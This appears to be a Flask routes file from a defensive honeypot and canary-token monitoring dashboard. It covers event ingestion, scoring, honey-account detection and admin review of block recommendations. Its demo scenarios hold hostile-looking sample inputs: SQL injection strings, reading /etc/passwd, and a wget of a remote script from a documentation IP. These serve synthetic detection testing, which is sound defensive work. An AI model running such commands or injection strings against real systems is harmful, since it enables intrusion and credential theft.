import json, random, time
from datetime import datetime, timezone, timedelta
from flask import Blueprint, jsonify, render_template, request, current_app, session
from . import db, detection, response, socketio, intel, integrations, profiling, metrics
from .auth import require, actor
from .config import Config
from .util import now

bp = Blueprint("bp", __name__)

def _identity(ev):
    """Honey-user logins and canary API keys are recognised here, before scoring."""
    d = ev["details"]
    if ev["event_type"] == "login_attempt":
        u = d.get("username", "").strip().lower()
        if u and db.q("SELECT 1 FROM honey_users WHERE username=?", (u,)):
            ev["event_type"], ev["asset"] = "honeyuser_auth", "Honey account"
    key = d.pop("api_key", None)
    if key:
        tok = key.replace("dxk_live_", "")[:40]
        if db.q("SELECT 1 FROM canary_tokens WHERE token=? AND kind='apikey'", (tok,)):
            ev["event_type"], ev["canary_id"], ev["asset"] = "canary_access", tok, "Canary API key"
            d["api_key"] = "dxk_live_" + tok[:4] + "..."
        else:
            d["api_key"] = "unrecognised"
    return ev

def process(raw):
    app = current_app._get_current_object()
    ev = _identity(detection.normalize(raw))
    cutoff = (datetime.now(timezone.utc) - timedelta(minutes=app.config["REPEAT_WINDOW_MIN"])).isoformat(timespec="milliseconds")
    recent = db.q("SELECT COUNT(*) n FROM events WHERE source=? AND ts>=?", (ev["source"], cutoff))[0]["n"]
    known = intel.cached(ev["source"])
    res = detection.classify(ev, recent, known)
    ts = now()
    eid = db.x("INSERT INTO events(ts,source,asset,event_type,severity,score,reason,factors,details,canary_id) VALUES(?,?,?,?,?,?,?,?,?,?)",
               (ts, ev["source"], ev["asset"], ev["event_type"], res["severity"], res["score"], res["reason"],
                json.dumps(res["factors"]), json.dumps(ev["details"]), ev["canary_id"]))
    db.audit(f"event:{eid}", "classified", f"{res['severity']} ({res['score']})")
    rid = response.maybe_recommend(ev["source"], eid, res["score"])
    out = {"id": eid, "ts": ts, **{k: ev[k] for k in ("source", "asset", "event_type", "canary_id")}, **res, "details": ev["details"]}
    socketio.emit("new_event", out)
    if rid:
        socketio.emit("new_recommendation", {"id": rid})
    if known is None:
        intel.enrich_async(app, ev["source"])
    integrations.dispatch(app, out, rid)
    return out

def _decode(row):
    row["factors"] = json.loads(row["factors"]); row["details"] = json.loads(row["details"]); return row

@socketio.on("connect")
def _connect():
    if not session.get("user"):
        return False  # unauthenticated sockets get no event stream

@bp.get("/")
@require("analyst", page=True)
def dashboard():
    return render_template("dashboard.html")

@bp.get("/login")
def login_page():
    return render_template("login.html")

@bp.post("/api/ingest")
def ingest():
    import hmac
    if not hmac.compare_digest(request.headers.get("X-Ingest-Key", ""), current_app.config["INGEST_KEY"]):
        return jsonify({"error": "unauthorized"}), 401
    try:
        return jsonify(process(request.get_json(silent=True) or {})), 201
    except ValueError as e:
        return jsonify({"error": str(e)}), 400

@bp.get("/api/events")
@require("analyst")
def events():
    limit = max(1, min(int(request.args.get("limit", 100)), 500))
    return jsonify([_decode(r) for r in db.q("SELECT * FROM events ORDER BY id DESC LIMIT ?", (limit,))])

@bp.get("/api/events/<int:eid>")
@require("analyst")
def event_detail(eid):
    rows = db.q("SELECT * FROM events WHERE id=?", (eid,))
    if not rows:
        return jsonify({"error": "not found"}), 404
    ev = _decode(rows[0])
    ev["history"] = db.q("SELECT ts,action,note,actor FROM audit WHERE ref=? ORDER BY id", (f"event:{eid}",))
    sess = [_decode(r) for r in db.q("SELECT * FROM events WHERE source=? ORDER BY id", (ev["source"],))]
    ev["profile"], ev["intel"] = profiling.profile(sess), intel.cached(ev["source"])
    return jsonify(ev)

@bp.get("/api/sessions/<source>")
@require("analyst")
def session_events(source):
    return jsonify([_decode(r) for r in db.q("SELECT * FROM events WHERE source=? ORDER BY id", (source[:64],))])

@bp.get("/api/stats")
@require("analyst")
def stats():
    sev = {"Low": 0, "Medium": 0, "High": 0, "Critical": 0}
    sev.update({r["severity"]: r["n"] for r in db.q("SELECT severity, COUNT(*) n FROM events GROUP BY severity")})
    return jsonify({
        "total": db.q("SELECT COUNT(*) n FROM events")[0]["n"], "severity": sev,
        "types": {r["event_type"]: r["n"] for r in db.q("SELECT event_type, COUNT(*) n FROM events GROUP BY event_type")},
        "top_sources": db.q("SELECT source, COUNT(*) n, MAX(score) max_score FROM events GROUP BY source ORDER BY max_score DESC, n DESC LIMIT 5"),
        "canary_hits": db.q("SELECT COUNT(*) n FROM events WHERE event_type IN ('canary_access','honeyuser_auth')")[0]["n"],
        "timeline": db.q("SELECT substr(ts,12,5) minute, COUNT(*) n FROM events GROUP BY substr(ts,1,16) ORDER BY substr(ts,1,16) DESC LIMIT 20")[::-1]})

@bp.get("/api/metrics")
@require("analyst")
def metrics_view():
    """Everything the dashboard's charts need in one round trip."""
    return jsonify(metrics.summary())

@bp.get("/api/recommendations")
@require("analyst")
def recs():
    return jsonify(db.q("SELECT * FROM recommendations ORDER BY id DESC LIMIT 50"))

@bp.post("/api/recommendations/<int:rid>/review")
@require("admin")
def review(rid):
    from . import lifecycle
    try:
        status = response.review(rid, (request.get_json(silent=True) or {}).get("decision", ""), actor())
    except ValueError as e:
        return jsonify({"error": str(e)}), 400
    except LookupError as e:
        return jsonify({"error": str(e)}), 404
    if status == "approved":
        lifecycle.on_block_approved(current_app.config, rid, actor())
    socketio.emit("new_recommendation", {"id": rid})
    return jsonify({"id": rid, "status": status, "note": "No firewall was changed. Apply the rule yourself."})

# Delays are the point: bots are fast and metronomic, humans are slow and irregular.
SCENARIOS = {
    "bot": ("203.0.113.77", [(0, "page_probe", "Fake Admin Portal", {"path": "/admin"}),
        *[(0.4, "login_attempt", "Fake Admin Portal", {"username": u, "password_length": "8"}) for u in ("admin", "root", "administrator", "test")],
        (0.4, "db_query", "Fake Database", {"query": "' OR 1=1--"}), (0.4, "page_probe", "Fake Admin Portal", {"path": "/wp-login.php"})]),
    "operator": ("198.51.100.23", [(0, "page_probe", "Fake Admin Portal", {"path": "/admin"}),
        (3, "login_attempt", "Fake Admin Portal", {"username": "svc-backup-admin", "password_length": "14"}),
        (9, "terminal_command", "Simulated Terminal", {"command": "whoami"}), (2.5, "terminal_command", "Simulated Terminal", {"command": "uname -a"}),
        (14, "terminal_command", "Simulated Terminal", {"command": "cat /etc/passwd"}), (4, "db_query", "Fake Database", {"query": "SELECT * FROM users WHERE id=1 OR 1=1--"}),
        (21, "terminal_command", "Simulated Terminal", {"command": "wget http://198.51.100.9/x.sh"}), (6, "canary_access", "Bait File", {"file": "customer_export.csv"})]),
}

@bp.post("/api/simulate")
@require("admin")
def simulate():
    """Safe demo: synthetic events from RFC 5737 documentation IPs. No real traffic."""
    name = (request.get_json(silent=True) or {}).get("scenario", "bot")
    if name not in SCENARIOS:
        return jsonify({"error": "scenario must be bot or operator"}), 400
    src, steps = SCENARIOS[name]
    app = current_app._get_current_object()
    if name == "operator":
        db.x("INSERT OR IGNORE INTO honey_users(username,note,created_ts) VALUES(?,?,?)", ("svc-backup-admin", "demo honey user", now()))
    def run():
        with app.app_context():
            for delay, et, asset, d in steps:
                time.sleep(delay)
                process({"event_type": et, "source": src, "asset": asset, "details": d,
                         "canary_id": "CNY-DEMO-0001" if et == "canary_access" else None})
    socketio.start_background_task(run)
    return jsonify({"status": "started", "scenario": name, "steps": len(steps)}), 202
